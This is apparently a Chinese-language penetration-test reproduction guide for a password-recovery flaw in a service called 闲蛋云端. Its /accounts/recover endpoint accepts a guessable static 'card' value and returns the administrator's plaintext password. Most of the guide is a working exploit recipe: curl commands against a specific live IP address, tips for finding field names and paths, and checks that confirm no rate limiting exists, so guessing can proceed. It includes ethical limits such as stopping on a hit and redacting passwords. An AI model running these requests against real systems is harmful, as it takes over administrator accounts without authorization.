# 闲蛋云端 /accounts/recover：单一静态 card 凭据 → 直接回吐管理员明文口令

## 结论
找回口令接口只比对一个**静态、可猜/可枚举**的 `card` 字段，
命中后不重置口令，而是**直接把管理员的明文用户名与口令回吐在响应里**。
零频控、零锁定、零验证码、零二次验证。

## 前置
- 目标 `http://<ip>:9000` 可达（JSON API；明文 HTTP）
- 一个待测的 `card` 值（可为单值/少量候选，**不要盲扫大字典**）
- 直连 `curl --noproxy '*'`（走代理结果会被改写）

## 复现
```bash
B='http://114.66.47.108:9000'
# ① 探接口契约（发空体看必填字段报错）
curl -sS --noproxy '*' -X POST "$B/accounts/recover" \
  -H 'Content-Type: application/json' -d '{}'
# ② 提交 card
curl -sS --noproxy '*' -X POST "$B/accounts/recover" \
  -H 'Content-Type: application/json' -d '{"card":"<候选值>"}' -w '\n%{http_code} %{size_download}\n'
# → 命中时 200，响应体直接含管理员 username / password 明文
```

## 判据
1. 命中返回 200 且响应体出现**明文口令字段**（不是"重置邮件已发送"这类话术）
2. 错误 card 返回稳定失败态（长度/文案与命中明显二分）
3. 连续 N 发（≥20）无 429、无锁定、无验证码升级 ⇒ 可做小规模在线校验

## 常见失败原因
- 全 404：路径大小写/前缀不同（试 `/api/accounts/recover`、`/account/recover`）
- 全 500：body 里字段名不同（`card`/`cardNo`/`code`），先发 `{}` 看报错里的字段名
- 回显脱敏（显示 `****`）：说明该实例修过；不要把脱敏当命中
- 走代理 → 响应被改写，一律 `--noproxy '*'`

## 红线与分级
- 命中即停，不要继续枚举他人 card；不要把回吐口令写进报告正文（用 `<REDACTED>`）
- 定级按"可直接取得后台管理员口令"取 high/critical，但需注明该口令是否仍有效（登录验证一次即可）